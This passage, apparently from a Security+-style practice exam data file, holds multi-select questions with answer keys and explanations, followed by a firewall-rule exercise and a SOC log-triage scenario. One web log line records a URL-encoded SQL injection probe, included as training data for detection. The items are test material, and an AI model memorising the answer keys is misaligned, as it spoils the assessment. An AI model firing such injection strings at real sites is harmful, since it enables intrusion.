today?","options":[{"id":"A","text":"MD5","correct":true},{"id":"B","text":"AES","correct":false},{"id":"C","text":"SHA-256","correct":true},{"id":"D","text":"RSA","correct":false},{"id":"E","text":"3DES","correct":false}],"selectCount":2,"explanation":"MD5 and SHA-256 are hashing algorithms. AES/3DES are symmetric encryption; RSA is asymmetric.","reference":"Objective 1.4"},{"id":"r206","type":"mcq-multi","domain":"2.0","obj":"2.2","stem":"**SELECT TWO.** A security awareness trainer is building a module on manipulation tactics that target people rather than technology. Which TWO are social engineering techniques?","options":[{"id":"A","text":"Pretexting","correct":true},{"id":"B","text":"Buffer overflow","correct":false},{"id":"C","text":"Tailgating","correct":true},{"id":"D","text":"SQL injection","correct":false},{"id":"E","text":"ARP spoofing","correct":false}],"selectCount":2,"explanation":"Pretexting and tailgating are social engineering. Buffer overflow, SQLi, and ARP spoofing are technical.","reference":"Objective 2.2"},{"id":"r207","type":"mcq-multi","domain":"4.0","obj":"4.6","stem":"**SELECT TWO.** An audit finds the domain password policy allows unlimited login attempts and never requires users to change passwords. Which TWO settings address these specific gaps?","options":[{"id":"A","text":"Password complexity","correct":false},{"id":"B","text":"Password expiration","correct":true},{"id":"C","text":"Password reuse","correct":false},{"id":"D","text":"Account lockout","correct":true},{"id":"E","text":"Password managers","correct":false}],"selectCount":2,"explanation":"Password expiration requires periodic changes; account lockout limits failed attempts.","reference":"Objective 4.6"},{"id":"r208","type":"mcq-multi","domain":"3.0","obj":"3.1","stem":"**SELECT TWO.** A company plans to run some workloads on-premises and others in a public cloud, connected as a hybrid environment. Which TWO challenges are commonly associated with this model?","options":[{"id":"A","text":"Network protection mismatches","correct":true},{"id":"B","text":"Simplified compliance","correct":false},{"id":"C","text":"Data sovereignty concerns","correct":true},{"id":"D","text":"Reduced cost","correct":false},{"id":"E","text":"Simplified migration","correct":false}],"selectCount":2,"explanation":"Hybrid clouds face network security mismatches and data sovereignty concerns.","reference":"Objective 3.1"},{"id":"r209","type":"mcq-multi","domain":"4.0","obj":"4.5","stem":"**SELECT TWO.** A public web server in the DMZ serves a marketing site over HTTP and HTTPS. Which TWO inbound ports should the DMZ firewall allow from the Internet?","options":[{"id":"A","text":"22 (SSH)","correct":false},{"id":"B","text":"80 (HTTP)","correct":true},{"id":"C","text":"443 (HTTPS)","correct":true},{"id":"D","text":"3306 (MySQL)","correct":false},{"id":"E","text":"3389 (RDP)","correct":false}],"selectCount":2,"explanation":"Only HTTP (80) and HTTPS (443) should be exposed inbound to a DMZ web server.","reference":"Objective 4.5"},{"id":"r210","type":"mcq-multi","domain":"2.0","obj":"2.4","stem":"**SELECT TWO.** A help desk receives several calls at once from users who cannot open files. Which TWO indicators MOST strongly suggest ransomware?","options":[{"id":"A","text":"Files renamed with unusual extensions","correct":true},{"id":"B","text":"Increased CPU from cryptocurrency mining","correct":false},{"id":"C","text":"Ransom note file on desktop","correct":true},{"id":"D","text":"Deleted browser history","correct":false},{"id":"E","text":"Slow network performance","correct":false}],"selectCount":2,"explanation":"Ransomware typically renames files with new extensions and drops ransom notes.","reference":"Objective 2.4"},{"id":"r211","type":"mcq-multi","domain":"5.0","obj":"5.3","stem":"**SELECT TWO.** A company is formalizing third-party risk management for its critical vendors. Which TWO items provide assurance about a vendor's security?","options":[{"id":"A","text":"SLA","correct":false},{"id":"B","text":"Incident report","correct":false},{"id":"C","text":"SOC 2 report","correct":true},{"id":"D","text":"Vulnerability scan","correct":false},{"id":"E","text":"Right to audit clause","correct":true}],"selectCount":2,"explanation":"SOC 2 reports and right-to-audit clauses are key third-party risk management tools.","reference":"Objective 5.3"},{"id":"r212","type":"mcq-multi","domain":"3.0","obj":"3.1","stem":"**SELECT TWO.** A platform team is moving from console click-ops to Terraform templates. Which TWO benefits of infrastructure as code should they expect?","options":[{"id":"A","text":"Manual configuration control","correct":false},{"id":"B","text":"Version-controlled infrastructure","correct":true},{"id":"C","text":"Consistent and repeatable deployments","correct":true},{"id":"D","text":"Reduced need for documentation","correct":false},{"id":"E","text":"Physical hardware management","correct":false}],"selectCount":2,"explanation":"IaC provides version control and consistent, repeatable deployments.","reference":"Objective 3.1"},{"id":"r213","type":"mcq-multi","domain":"4.0","obj":"4.4","stem":"**SELECT TWO.** A SOC is evaluating SIEM products. Which TWO capabilities are core functions of a SIEM?","options":[{"id":"A","text":"Log aggregation from many sources","correct":true},{"id":"B","text":"Inline blocking of malicious packets","correct":false},{"id":"C","text":"Event correlation and alerting","correct":true},{"id":"D","text":"Automated patch deployment","correct":false},{"id":"E","text":"Certificate issuance","correct":false}],"selectCount":2,"explanation":"SIEM systems aggregate logs and correlate events to detect threats.","reference":"Objective 4.4"},{"id":"r214","type":"mcq-multi","domain":"1.0","obj":"1.4","stem":"**SELECT TWO.** An architect needs algorithms that use a public/private key pair for key exchange and digital signatures. Which TWO are asymmetric?","options":[{"id":"A","text":"AES","correct":false},{"id":"B","text":"RSA","correct":true},{"id":"C","text":"SHA-256","correct":false},{"id":"D","text":"ECC","correct":true},{"id":"E","text":"3DES","correct":false}],"selectCount":2,"explanation":"RSA and ECC are asymmetric algorithms using public/private key pairs.","reference":"Objective 1.4"},{"id":"r215","type":"mcq-multi","domain":"2.0","obj":"2.4","stem":"**SELECT TWO.** An analyst is reviewing attacks that let an adversary read or alter traffic between two hosts. Which TWO attack types involve intercepting network traffic?","options":[{"id":"A","text":"SQL injection","correct":false},{"id":"B","text":"ARP poisoning","correct":true},{"id":"C","text":"On-path attack","correct":true},{"id":"D","text":"Brute force","correct":false},{"id":"E","text":"Logic bomb","correct":false}],"selectCount":2,"explanation":"ARP poisoning and on-path attacks involve intercepting network traffic.","reference":"Objective 2.4"},{"id":"r216","type":"mcq-multi","domain":"3.0","obj":"3.1","stem":"**SELECT TWO.** A company is replacing its flat network and VPN with a zero trust architecture. Which TWO characteristics should the new design include?","options":[{"id":"A","text":"Implicit trust inside the network","correct":false},{"id":"B","text":"Continuous verification of every request","correct":true},{"id":"C","text":"Micro-segmentation","correct":true},{"id":"D","text":"Perimeter-only security","correct":false},{"id":"E","text":"Trust but verify","correct":false}],"selectCount":2,"explanation":"Zero trust requires continuous verification and micro-segmentation.","reference":"Objective 3.1"},{"id":"r217","type":"mcq-multi","domain":"4.0","obj":"4.8","stem":"**SELECT TWO.** A worm is spreading from an infected server to other hosts. Which TWO actions belong to the containment phase of incident response?","options":[{"id":"A","text":"Isolating affected systems","correct":true},{"id":"B","text":"Conducting lessons learned","correct":false},{"id":"C","text":"Blocking malicious IPs at firewall","correct":true},{"id":"D","text":"Updating security policies","correct":false},{"id":"E","text":"Creating final report","correct":false}],"selectCount":2,"explanation":"Isolating systems and blocking malicious traffic are containment actions.","reference":"Objective 4.8"},{"id":"r218","type":"mcq-multi","domain":"5.0","obj":"5.1","stem":"**SELECT TWO.** A new CISO is establishing a security governance program for the organization. Which TWO are elements of security governance?","options":[{"id":"A","text":"Policies and standards","correct":true},{"id":"B","text":"Packet filtering rules","correct":false},{"id":"C","text":"Defined roles and responsibilities","correct":true},{"id":"D","text":"Endpoint antivirus signatures","correct":false},{"id":"E","text":"Network topology diagrams","correct":false}],"selectCount":2,"explanation":"Security governance includes policies, standards, roles, and responsibilities.","reference":"Objective 5.1"},{"id":"r219","type":"mcq-multi","domain":"2.0","obj":"2.4","stem":"**SELECT TWO.** A wireless survey team is briefing staff on threats specific to Wi-Fi. Which TWO are wireless attacks?","options":[{"id":"A","text":"Evil twin","correct":true},{"id":"B","text":"SQL injection","correct":false},{"id":"C","text":"Deauthentication","correct":true},{"id":"D","text":"Buffer overflow","correct":false},{"id":"E","text":"Phishing","correct":false}],"selectCount":2,"explanation":"Evil twin and deauthentication are wireless-specific attack types.","reference":"Objective 2.4"},{"id":"r220","type":"mcq-multi","domain":"3.0","obj":"3.3","stem":"**SELECT TWO.** A compliance requirement states that customer data must be encrypted while stored. Which TWO controls provide encryption at rest?","options":[{"id":"A","text":"TLS","correct":false},{"id":"B","text":"BitLocker","correct":true},{"id":"C","text":"VPN","correct":false},{"id":"D","text":"Database column encryption","correct":true},{"id":"E","text":"SSH","correct":false}],"selectCount":2,"explanation":"BitLocker and database column encryption protect data at rest.","reference":"Objective 3.3"},{"id":"r221","type":"mcq-multi","domain":"4.0","obj":"4.3","stem":"**SELECT TWO.** A security manager wants to invest in activities that find weaknesses or threats before an incident happens. Which TWO are proactive measures?","options":[{"id":"A","text":"Threat hunting","correct":true},{"id":"B","text":"Incident response","correct":false},{"id":"C","text":"Vulnerability scanning","correct":true},{"id":"D","text":"Forensic analysis","correct":false},{"id":"E","text":"Post-mortem review","correct":false}],"selectCount":2,"explanation":"Threat hunting and vulnerability scanning proactively identify threats.","reference":"Objective 4.3"},{"id":"r222","type":"mcq-multi","domain":"5.0","obj":"5.2","stem":"**SELECT TWO.** Leadership wants risk expressed in dollars. Which TWO inputs are used in a quantitative risk analysis?","options":[{"id":"A","text":"Single Loss Expectancy (SLE)","correct":true},{"id":"B","text":"High/medium/low likelihood ratings","correct":false},{"id":"C","text":"Annual Rate of Occurrence (ARO)","correct":true},{"id":"D","text":"Heat-map color coding","correct":false},{"id":"E","text":"Control maturity scores","correct":false}],"selectCount":2,"explanation":"SLE and ARO are quantitative inputs used to calculate ALE.","reference":"Objective 5.2"},{"id":"r223","type":"mcq-multi","domain":"1.0","obj":"1.4","stem":"**SELECT TWO.** A VPN design uses a single shared secret key to encrypt bulk traffic. Which TWO algorithms are symmetric ciphers?","options":[{"id":"A","text":"RSA","correct":false},{"id":"B","text":"AES","correct":true},{"id":"C","text":"ECC","correct":false},{"id":"D","text":"3DES","correct":true},{"id":"E","text":"Diffie-Hellman","correct":false}],"selectCount":2,"explanation":"AES and 3DES use the same key for encryption and decryption.","reference":"Objective 1.4"},{"id":"r224","type":"mcq-multi","domain":"2.0","obj":"2.4","stem":"**SELECT TWO.** An analyst suspects a brute force attack against the VPN portal. Which TWO indicators support this suspicion?","options":[{"id":"A","text":"Multiple failed login attempts from one IP","correct":true},{"id":"B","text":"Files renamed with .encrypted extension","correct":false},{"id":"C","text":"Account lockout notifications","correct":true},{"id":"D","text":"Ransom notes on desktop","correct":false},{"id":"E","text":"DNS query anomalies","correct":false}],"selectCount":2,"explanation":"Repeated failed logins and account lockouts indicate brute force attempts.","reference":"Objective 2.4"},{"id":"r225","type":"mcq-multi","domain":"3.0","obj":"3.2","stem":"**SELECT TWO.** A hospital is splitting its flat network into separate segments for clinical devices, guest Wi-Fi and back-office systems. Which TWO benefits should it expect?","options":[{"id":"A","text":"Reduced lateral movement","correct":true},{"id":"B","text":"Increased broadcast domain size","correct":false},{"id":"C","text":"Improved compliance posture","correct":true},{"id":"D","text":"Simplified network management","correct":false},{"id":"E","text":"Fewer firewalls needed","correct":false}],"selectCount":2,"explanation":"Segmentation limits lateral movement and helps meet compliance requirements.","reference":"Objective 3.2"},{"id":"r226","type":"mcq-multi","domain":"4.0","obj":"4.5","stem":"**SELECT TWO.** A company deploys a web application firewall in front of its customer portal. Which TWO attacks is the WAF designed to filter?","options":[{"id":"A","text":"SQL injection","correct":true},{"id":"B","text":"ARP poisoning","correct":false},{"id":"C","text":"Cross-site scripting","correct":true},{"id":"D","text":"Volumetric UDP flood","correct":false},{"id":"E","text":"Evil twin access points","correct":false}],"selectCount":2,"explanation":"WAFs prevent SQL injection and filter XSS attacks at the application layer.","reference":"Objective 4.5"},{"id":"r227","type":"mcq-multi","domain":"5.0","obj":"5.4","stem":"**SELECT TWO.** A US company begins collecting personal data from customers in the EU. Which TWO obligations can GDPR impose on it?","options":[{"id":"A","text":"Appoint Data Protection Officer","correct":true},{"id":"B","text":"Use only symmetric encryption","correct":false},{"id":"C","text":"Provide data breach notification within 72 hours","correct":true},{"id":"D","text":"Use RAID for all data","correct":false},{"id":"E","text":"Maintain physical-only backups","correct":false}],"selectCount":2,"explanation":"GDPR requires a DPO and 72-hour breach notification.","reference":"Objective 5.4"},{"id":"r228","type":"mcq-multi","domain":"2.0","obj":"2.4","stem":"**SELECT TWO.** An EDR report describes an intrusion that left almost no files on disk. Which TWO techniques are characteristic of fileless malware?","options":[{"id":"A","text":"PowerShell script execution in memory","correct":true},{"id":"B","text":"Installing a .exe file on disk","correct":false},{"id":"C","text":"WMI persistence mechanisms","correct":true},{"id":"D","text":"Creating a new file on the desktop","correct":false},{"id":"E","text":"Modifying the boot sector","correct":false}],"selectCount":2,"explanation":"Fileless malware uses PowerShell and WMI to operate entirely in memory.","reference":"Objective 2.4"},{"id":"r229","type":"mcq-multi","domain":"4.0","obj":"4.6","stem":"**SELECT TWO.** An identity team is documenting the lifecycle of user identities from hire to termination. Which TWO are components of identity and access management?","options":[{"id":"A","text":"Provisioning and deprovisioning","correct":true},{"id":"B","text":"Packet filtering","correct":false},{"id":"C","text":"Authentication","correct":true},{"id":"D","text":"VLAN tagging","correct":false},{"id":"E","text":"Full-disk encryption","correct":false}],"selectCount":2,"explanation":"Identity management includes provisioning accounts and authenticating users.","reference":"Objective 4.6"},{"id":"r230","type":"mcq-multi","domain":"3.0","obj":"3.4","stem":"**SELECT TWO.** A company's only data center sits in a hurricane zone. Which TWO strategies protect against the loss of the entire site?","options":[{"id":"A","text":"Geographic dispersal","correct":true},{"id":"B","text":"RAID arrays","correct":false},{"id":"C","text":"Hot site availability","correct":true},{"id":"D","text":"UPS systems","correct":false},{"id":"E","text":"Port security","correct":false}],"selectCount":2,"explanation":"Geographic dispersal and hot sites protect against entire site failures.","reference":"Objective 3.4"},{"id":"r231","type":"mcq-multi","domain":"1.0","obj":"1.4","stem":"**SELECT TWO.** A contract is sent with a digital signature applied by the sender's private key. Which TWO assurances does the signature give the recipient?","options":[{"id":"A","text":"Authentication of the sender","correct":true},{"id":"B","text":"Encrypting the message body","correct":false},{"id":"C","text":"Integrity verification","correct":true},{"id":"D","text":"Key exchange","correct":false},{"id":"E","text":"Data compression","correct":false}],"selectCount":2,"explanation":"Digital signatures provide authentication (proving sender identity) and integrity verification.","reference":"Objective 1.4"},{"id":"r232","type":"mcq-multi","domain":"5.0","obj":"5.5","stem":"**SELECT TWO.** A board asks which kinds of audits the organization can use to test its security program. Which TWO are types of security audits?","options":[{"id":"A","text":"Internal audit","correct":true},{"id":"B","text":"Vulnerability scan","correct":false},{"id":"C","text":"External audit","correct":true},{"id":"D","text":"Penetration test","correct":false},{"id":"E","text":"Risk register","correct":false}],"selectCount":2,"explanation":"Internal and external audits are the two main types of security audits.","reference":"Objective 5.5"},{"id":"r233","type":"mcq-multi","domain":"4.0","obj":"4.9","stem":"**SELECT TWO.** An investigator is collecting evidence after a suspected data theft from a file server. Which TWO are valuable digital forensic data sources?","options":[{"id":"A","text":"Network traffic captures","correct":true},{"id":"B","text":"Vulnerability scan reports","correct":false},{"id":"C","text":"System memory dumps","correct":true},{"id":"D","text":"Change advisory board minutes","correct":false},{"id":"E","text":"Data classification policy","correct":false}],"selectCount":2,"explanation":"Network captures and memory dumps are critical forensic evidence sources.","reference":"Objective 4.9"},{"id":"r234","type":"mcq-multi","domain":"2.0","obj":"2.4","stem":"**SELECT TWO.** An e-commerce site's monitoring shows unusual behaviour during a sale. Which TWO indicators MOST strongly suggest a DDoS attack?","options":[{"id":"A","text":"Sudden spike in traffic from many IPs","correct":true},{"id":"B","text":"Single failed login attempt","correct":false},{"id":"C","text":"Server response times dramatically increase","correct":true},{"id":"D","text":"Password policy change","correct":false},{"id":"E","text":"New user account created","correct":false}],"selectCount":2,"explanation":"Traffic spikes from many sources and degraded performance indicate DDoS.","reference":"Objective 2.4"},{"id":"r235","type":"mcq-multi","domain":"3.0","obj":"3.4","stem":"**SELECT TWO.** A media company is considering a content delivery network for its public website. Which TWO benefits does a CDN provide?","options":[{"id":"A","text":"DDoS mitigation","correct":true},{"id":"B","text":"Direct database access","correct":false},{"id":"C","text":"Reduced latency through edge caching","correct":true},{"id":"D","text":"Increased LAN bandwidth","correct":false},{"id":"E","text":"Physical security improvement","correct":false}],"selectCount":2,"explanation":"CDNs provide DDoS mitigation and reduced latency through distributed edge caching.","reference":"Objective 3.4"},{"id":"r236","type":"mcq-multi","domain":"4.0","obj":"4.7","stem":"**SELECT TWO.** A SOC is evaluating SOAR platforms to reduce analyst workload. Which TWO are key features of SOAR?","options":[{"id":"A","text":"Automated incident response workflows","correct":true},{"id":"B","text":"Physical access management","correct":false},{"id":"C","text":"Playbook-driven orchestration","correct":true},{"id":"D","text":"Packet capture storage","correct":false},{"id":"E","text":"Hardware key storage","correct":false}],"selectCount":2,"explanation":"SOAR provides automated workflows and playbook-driven orchestration for security operations.","reference":"Objective 4.7"},{"id":"r237","type":"mcq-multi","domain":"5.0","obj":"5.2","stem":"**SELECT TWO.** An organization is starting its annual risk assessment. Which TWO are purposes of the assessment?","options":[{"id":"A","text":"Identify threats and vulnerabilities","correct":true},{"id":"B","text":"Replace existing security controls","correct":false},{"id":"C","text":"Evaluate impact and likelihood","correct":true},{"id":"D","text":"Eliminate all residual risk","correct":false},{"id":"E","text":"Guarantee system uptime","correct":false}],"selectCount":2,"explanation":"Risk assessment identifies threats/vulnerabilities and evaluates their impact and likelihood.","reference":"Objective 5.2"},{"id":"r238","type":"mcq-multi","domain":"1.0","obj":"1.2","stem":"**SELECT TWO.** A RADIUS server is deployed to provide AAA for network devices. Which TWO are components of AAA?","options":[{"id":"A","text":"Authentication","correct":true},{"id":"B","text":"Automation","correct":false},{"id":"C","text":"Accounting","correct":true},{"id":"D","text":"Acceleration","correct":false},{"id":"E","text":"Aggregation","correct":false}],"selectCount":2,"explanation":"AAA = Authentication, Authorization, and Accounting.","reference":"Objective 1.2"},{"id":"r239","type":"mcq-multi","domain":"2.0","obj":"2.2","stem":"**SELECT TWO.** A physical security consultant is assessing a reception area and open-plan office. Which TWO threats should be included?","options":[{"id":"A","text":"Tailgating through secure doors","correct":true},{"id":"B","text":"SQL injection","correct":false},{"id":"C","text":"Shoulder surfing credentials","correct":true},{"id":"D","text":"Buffer overflow","correct":false},{"id":"E","text":"DNS poisoning","correct":false}],"selectCount":2,"explanation":"Tailgating and shoulder surfing are physical security threats.","reference":"Objective 2.2"},{"id":"r240","type":"mcq-multi","domain":"3.0","obj":"3.1","stem":"**SELECT TWO.** A European bank is moving customer records to a global cloud provider. Which TWO factors are data sovereignty considerations?","options":[{"id":"A","text":"Region where the data is physically stored","correct":true},{"id":"B","text":"Key length of the encryption algorithm","correct":false},{"id":"C","text":"Laws of the country where data resides","correct":true},{"id":"D","text":"Bandwidth of the provider's network","correct":false},{"id":"E","text":"Provider's billing currency","correct":false}],"selectCount":2,"explanation":"Data sovereignty concerns where data is stored geographically and applicable local laws.","reference":"Objective 3.1"},{"id":"r241","type":"mcq-multi","domain":"4.0","obj":"4.7","stem":"**SELECT TWO.** A SOC is justifying a budget for security automation. Which TWO are realistic benefits?","options":[{"id":"A","text":"Faster incident response times","correct":true},{"id":"B","text":"Elimination of all false positives","correct":false},{"id":"C","text":"Consistent execution of repetitive tasks","correct":true},{"id":"D","text":"No further need for analysts","correct":false},{"id":"E","text":"Guaranteed detection of zero-days","correct":false}],"selectCount":2,"explanation":"Automation speeds response and ensures consistent execution of repetitive tasks.","reference":"Objective 4.7"},{"id":"r242","type":"mcq-multi","domain":"5.0","obj":"5.1","stem":"**SELECT TWO.** A company is writing its first incident response plan. Which TWO elements should the plan contain?","options":[{"id":"A","text":"Communication procedures","correct":true},{"id":"B","text":"Asset depreciation schedule","correct":false},{"id":"C","text":"Escalation paths","correct":true},{"id":"D","text":"Software license inventory","correct":false},{"id":"E","text":"Marketing approval workflow","correct":false}],"selectCount":2,"explanation":"IR plans include communication procedures and escalation paths.","reference":"Objective 5.1"},{"id":"r243","type":"mcq-multi","domain":"2.0","obj":"2.4","stem":"**SELECT TWO.** An auditor recovers a file of unsalted password hashes from a compromised server. Which TWO are password attacks an adversary could use against it?","options":[{"id":"A","text":"Dictionary attack","correct":true},{"id":"B","text":"DDoS","correct":false},{"id":"C","text":"Rainbow table attack","correct":true},{"id":"D","text":"ARP spoofing","correct":false},{"id":"E","text":"DNS poisoning","correct":false}],"selectCount":2,"explanation":"Dictionary attacks and rainbow table attacks are password-specific attack types.","reference":"Objective 2.4"},{"id":"r244","type":"mcq-multi","domain":"3.0","obj":"3.1","stem":"**SELECT TWO.** A company is building a new data center. Which TWO are physical or environmental controls for the facility?","options":[{"id":"A","text":"Biometric access controls","correct":true},{"id":"B","text":"Host-based firewalls","correct":false},{"id":"C","text":"Environmental monitoring (temperature and humidity)","correct":true},{"id":"D","text":"Antivirus software","correct":false},{"id":"E","text":"Split-tunnel VPN","correct":false}],"selectCount":2,"explanation":"Biometric access and environmental monitoring are physical data center controls.","reference":"Objective 3.1"},{"id":"r245","type":"mcq-multi","domain":"4.0","obj":"4.9","stem":"**SELECT TWO.** A forensic analyst arrives at a compromised workstation that is still powered on. Which TWO are digital forensic data sources the analyst should collect?","options":[{"id":"A","text":"Volatile memory (RAM)","correct":true},{"id":"B","text":"Data retention policy","correct":false},{"id":"C","text":"Forensic image of the hard drive","correct":true},{"id":"D","text":"Vulnerability scan baseline","correct":false},{"id":"E","text":"Network diagram","correct":false}],"selectCount":2,"explanation":"RAM contents and forensic disk images are critical digital forensic data sources.","reference":"Objective 4.9"},{"id":"r246","type":"mcq-multi","domain":"5.0","obj":"5.4","stem":"**SELECT TWO.** A compliance manager is defining what the security compliance program must achieve. Which TWO are key components of security compliance?","options":[{"id":"A","text":"Adherence to regulations","correct":true},{"id":"B","text":"Marketing strategy","correct":false},{"id":"C","text":"Policy enforcement and evidence","correct":true},{"id":"D","text":"Product pricing","correct":false},{"id":"E","text":"Sales targets","correct":false}],"selectCount":2,"explanation":"Compliance requires adhering to regulations and enforcing internal policies.","reference":"Objective 5.4"},{"id":"r247","type":"mcq-multi","domain":"1.0","obj":"1.1","stem":"**SELECT TWO.** A risk assessment requires controls that stop an incident from occurring rather than detecting it. Which TWO are preventive controls?","options":[{"id":"A","text":"Firewall rules blocking traffic","correct":true},{"id":"B","text":"IDS alerts","correct":false},{"id":"C","text":"Encryption of data at rest","correct":true},{"id":"D","text":"Log monitoring","correct":false},{"id":"E","text":"Security cameras","correct":false}],"selectCount":2,"explanation":"Firewall rules and encryption are preventive — they stop threats before they occur.","reference":"Objective 1.1"},{"id":"r248","type":"mcq-multi","domain":"2.0","obj":"2.4","stem":"**SELECT TWO.** Malware spread across a company's network overnight without anyone clicking anything. Which TWO characteristics of worms explain this?","options":[{"id":"A","text":"Self-replication without user interaction","correct":true},{"id":"B","text":"Requires user to open email attachment","correct":false},{"id":"C","text":"Can spread across network shares automatically","correct":true},{"id":"D","text":"Only affects mobile devices","correct":false},{"id":"E","text":"Requires physical access","correct":false}],"selectCount":2,"explanation":"Worms self-replicate and spread across networks without user interaction.","reference":"Objective 2.4"},{"id":"r249","type":"mcq-multi","domain":"3.0","obj":"3.3","stem":"**SELECT TWO.** Remote employees send sensitive files to headquarters over the Internet. Which TWO controls protect the data in transit?","options":[{"id":"A","text":"TLS encryption","correct":true},{"id":"B","text":"Full disk encryption","correct":false},{"id":"C","text":"VPN tunneling","correct":true},{"id":"D","text":"Data masking at rest","correct":false},{"id":"E","text":"File-level encryption on storage","correct":false}],"selectCount":2,"explanation":"TLS and VPN tunneling protect data while it moves across networks.","reference":"Objective 3.3"},{"id":"r250","type":"mcq-multi","domain":"4.0","obj":"4.3","stem":"**SELECT TWO.** A new security analyst is assigned to the vulnerability management team. Which TWO activities are part of vulnerability management?","options":[{"id":"A","text":"Regular vulnerability scanning","correct":true},{"id":"B","text":"Writing the acceptable use policy","correct":false},{"id":"C","text":"Patch management","correct":true},{"id":"D","text":"Conducting exit interviews","correct":false},{"id":"E","text":"Badge access reviews","correct":false}],"selectCount":2,"explanation":"Vulnerability scanning and patch management are core vulnerability management activities.","reference":"Objective 4.3"},{"id":"r251","type":"mcq-multi","domain":"5.0","obj":"5.2","stem":"**SELECT TWO.** A risk analyst is calculating the annualized loss expectancy for a flood risk. Which TWO values are multiplied to produce the ALE?","options":[{"id":"A","text":"Single Loss Expectancy (SLE)","correct":true},{"id":"B","text":"Exposure Factor alone","correct":false},{"id":"C","text":"Annual Rate of Occurrence (ARO)","correct":true},{"id":"D","text":"Recovery Time Objective (RTO)","correct":false},{"id":"E","text":"Mean Time Between Failures (MTBF)","correct":false}],"selectCount":2,"explanation":"ALE = SLE x ARO. Exposure factor is used to compute SLE (asset value x EF) but is not multiplied directly into ALE; RTO and MTBF are availability metrics.","reference":"Objective 5.2"},{"id":"r252","type":"mcq-multi","domain":"1.0","obj":"1.4","stem":"**SELECT TWO.** A TLS configuration review lists the cipher suite components. Which TWO are key exchange mechanisms?","options":[{"id":"A","text":"Diffie-Hellman","correct":true},{"id":"B","text":"SHA-256","correct":false},{"id":"C","text":"ECDHE","correct":true},{"id":"D","text":"MD5","correct":false},{"id":"E","text":"AES","correct":false}],"selectCount":2,"explanation":"Diffie-Hellman and ECDHE are key exchange protocols for establishing shared secrets.","reference":"Objective 1.4"},{"id":"r253","type":"mcq-multi","domain":"3.0","obj":"3.4","stem":"**SELECT TWO.** An online banking platform must remain available if a single server fails. Which TWO designs provide high availability?","options":[{"id":"A","text":"Active-active clustering","correct":true},{"id":"B","text":"Single server deployment","correct":false},{"id":"C","text":"Load balancing across multiple servers","correct":true},{"id":"D","text":"Air-gapped network","correct":false},{"id":"E","text":"Manual failover","correct":false}],"selectCount":2,"explanation":"Active-active clusters and load balancing provide high availability.","reference":"Objective 3.4"},{"id":"r254","type":"mcq-multi","domain":"4.0","obj":"4.1","stem":"**SELECT TWO.** A company issues smartphones to field staff and manages them with MDM. Which TWO are MDM security features?","options":[{"id":"A","text":"Remote wipe capability","correct":true},{"id":"B","text":"DNS resolution","correct":false},{"id":"C","text":"Application allowlisting","correct":true},{"id":"D","text":"VLAN management","correct":false},{"id":"E","text":"QoS configuration","correct":false}],"selectCount":2,"explanation":"Remote wipe and application allowlisting are core MDM security features.","reference":"Objective 4.1"}];
const PBQ_SEEDS = [
  {
    "id": "pbq001",
    "type": "pbq-firewall",
    "domain": "3.0",
    "obj": "3.2",
    "title": "Firewall Rule Configuration",
    "scenario": "A healthcare organization has deployed a new clinical application server (10.10.5.20) in the DMZ. The server must accept HTTPS from the internet (any source), SSH only from the management VLAN (10.10.100.0/24), and database queries only from the internal application tier (10.10.2.0/24) on port 1433. All other traffic must be denied. Configure the ACL to enforce this policy.",
    "rules": [
      {
        "id": "r1",
        "src": "ANY",
        "dst": "10.10.5.20",
        "port": "443",
        "proto": "TCP",
        "action": "Allow",
        "correct": "Allow",
        "locked": false,
        "description": "HTTPS from internet to application server"
      },
      {
        "id": "r2",
        "src": "10.10.100.0/24",
        "dst": "10.10.5.20",
        "port": "22",
        "proto": "TCP",
        "action": "Deny",
        "correct": "Allow",
        "locked": false,
        "description": "SSH from Management VLAN"
      },
      {
        "id": "r3",
        "src": "10.10.2.0/24",
        "dst": "10.10.5.20",
        "port": "1433",
        "proto": "TCP",
        "action": "Deny",
        "correct": "Allow",
        "locked": false,
        "description": "SQL from Application Tier"
      },
      {
        "id": "r4",
        "src": "ANY",
        "dst": "10.10.5.20",
        "port": "80",
        "proto": "TCP",
        "action": "Allow",
        "correct": "Deny",
        "locked": false,
        "description": "HTTP to application server"
      },
      {
        "id": "r5",
        "src": "ANY",
        "dst": "10.10.5.20",
        "port": "ANY",
        "proto": "ANY",
        "action": "Allow",
        "correct": "Deny",
        "locked": false,
        "description": "All other traffic to application server"
      },
      {
        "id": "r6",
        "src": "10.10.5.20",
        "dst": "10.10.3.50",
        "port": "514",
        "proto": "UDP",
        "action": "Allow",
        "correct": "Allow",
        "locked": true,
        "description": "Syslog to SIEM (pre-configured)"
      }
    ],
    "explanation": "HTTPS should be open from any source (public app). SSH must be restricted to management VLAN only. Database port 1433 only from the app tier. HTTP (80) must be denied on a HTTPS-only server to prevent protocol downgrade. The default deny catches all other traffic. Syslog to SIEM is pre-configured and correct.",
    "reference": "Objective 3.2 — Enterprise Infrastructure Security"
  },
  {
    "id": "pbq002",
    "type": "pbq-log",
    "domain": "4.0",
    "obj": "4.2",
    "title": "Web Tier Alert Triage",
    "scenario": "A SOC analyst receives a P1 alert from the SIEM. The entries below come from the perimeter firewall, the IDS and the WAF over a six-minute window. Identify the attack, the attacker's source IP, the affected asset and the BEST remediation.",
    "logs": [
      {
        "ts": "08:42:11",
        "level": "info",
        "msg": "FW: permit tcp 198.51.100.44:54210 -> 203.0.113.10:80 rule=web-in"
      },
      {
        "ts": "08:42:15",
        "level": "info",
        "msg": "FW: permit tcp 198.51.100.44:54218 -> 203.0.113.10:80 rule=web-in"
      },
      {
        "ts": "08:42:18",
        "level": "warn",
        "msg": "IDS: sid=2013028 \"HTTP excessive requests\" src=198.51.100.44 dst=203.0.113.10:80 count=148/min"
      },
      {
        "ts": "08:42:19",
        "level": "info",
        "msg": "FW: permit tcp 10.0.0.55:51812 -> 172.16.5.10:22 rule=admin-ssh"
      },
      {
        "ts": "08:42:21",
        "level": "warn",
        "msg": "WEB: 198.51.100.44 \"GET /search?q=test HTTP/1.1\" 200 rate=420 req/s"
      },
      {
        "ts": "08:42:23",
        "level": "info",
        "msg": "DNS: 10.0.0.12 query PTR 10.5.0.10.in-addr.arpa -> 10.0.0.1"
      },
      {
        "ts": "08:42:25",
        "level": "crit",
        "msg": "WEB: 198.51.100.44 \"GET /search?q=a%27+OR+1%3D1-- HTTP/1.1\" 500"
      },
      {
        "ts": "08:42:27",
        "level": "warn",
        "msg": "WAF: rule 942100 matched ARGS:q src=198.51.100.44 uri=/search action=log"
      },
      {
        "ts": "08:42:28",
        "level": "info",
        "msg": "FW: permit udp 10.0.0.12:53122 -> 10.0.0.1:53 rule=internal-dns"
